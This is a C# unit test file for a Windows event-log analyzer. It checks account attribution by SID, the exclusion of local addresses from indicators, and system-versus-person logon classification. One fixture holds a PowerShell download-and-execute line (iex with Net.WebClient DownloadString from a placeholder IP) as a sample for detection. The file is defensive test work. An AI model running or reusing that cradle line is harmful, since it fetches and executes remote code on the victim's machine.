using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Linq;
using LogAnalyzer.Core.Models;
using LogAnalyzer.Core.Services;
using LogAnalyzer.Core.Services.Network;
using LogAnalyzer.Infrastructure;
using Xunit;
using static LogAnalyzer.UI.Tests.WindowsEvents;

namespace LogAnalyzer.UI.Tests
{
    /// <summary>The account is told by its SID; addresses of this computer are no indicators.</summary>
    public class SessionReview08AccountTests
    {
        private const string Sys = @"C:\Windows\System32\";
        private static ParsedEvent ScriptBy(string sid)
        {
            var e = Script("iex (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')");
            e.XmlData = e.XmlData!.Replace("<Security/>", $"<Security UserID='{sid}'/>");
            return e;
        }

        [Fact]
        public void A_script_event_with_a_sid_says_whose_it_is()
        {
            var plain = new LiveSecurityMonitoringEngine().EvaluateLiveEvent(ScriptBy("S-1-5-21-1-2-3-1104"))!.Plain;
            Assert.DoesNotContain("probele nu arată contul", plain);
            Assert.Contains("S-1-5-21-1-2-3-1104", plain);
            Assert.Contains("Windows", new LiveSecurityMonitoringEngine().EvaluateLiveEvent(ScriptBy("S-1-5-18"))!.Plain);
        }

        [Fact]
        public void Addresses_of_this_computer_are_not_indicators()
        {
            var found = SessionIndicators.Collect([new DetectedIssue { Explanation = "127.0.0.1 127.8.9.1 0.0.0.0 169.254.10.1 203.0.113.9 10.0.0.1" }]);
            Assert.Equal(["203.0.113.9", "10.0.0.1"], found.Indicators.Select(i => i.Value));
        }

        [Theory]
        [InlineData("S-1-5-20", "NETZWERKDIENST", false)]
        [InlineData("S-1-5-7", "ANONYMOUS-ANMELDUNG", false)]
        [InlineData("S-1-5-82-3006700770-424185619-1745488364-794895919-4004696415", "DefaultAppPool", false)]
        [InlineData(null, "NETZWERKDIENST", false)]
        [InlineData(null, "ANONYMOUS-ANMELDUNG", false)]
        [InlineData(null, "SERVICIU DE REȚEA", false)]
        [InlineData(null, "SERVICE RÉSEAU", false)]
        [InlineData(null, "DefaultAppPool", false)]
        [InlineData("S-1-5-21-1-2-3-1104", "ana", true)]
        [InlineData(null, "ana", true)]
        public void A_logon_of_the_system_is_not_a_person(string? sid, string name, bool person)
        {
            var e = Event(4624, Security, "Security", "An account was successfully logged on.", Data(("TargetUserSid", sid), ("TargetUserName", name), ("LogonType", "3")));
            Assert.Equal(person, EventFacts.Logon(e)!.IsPerson);
        }

        [Theory]
        [InlineData("S-1-5-20", "NETZWERKDIENST", 0)]
        [InlineData("S-1-5-21-1-2-3-1104", "ana", 1)]
        public void Rights_of_system_accounts_are_not_listed(string sid, string name, int rows)
        {
            var e = Event(4672, Security, "Security", "Special privileges assigned to new logon.",
                Data(("SubjectUserSid", sid), ("SubjectUserName", name), ("SubjectDomainName", "LAB"), ("PrivilegeList", "SeDebugPrivilege")));
            Assert.Equal(rows, new StandaloneSamAuditEngine().Analyze([e]).Count);
        }
    }
}
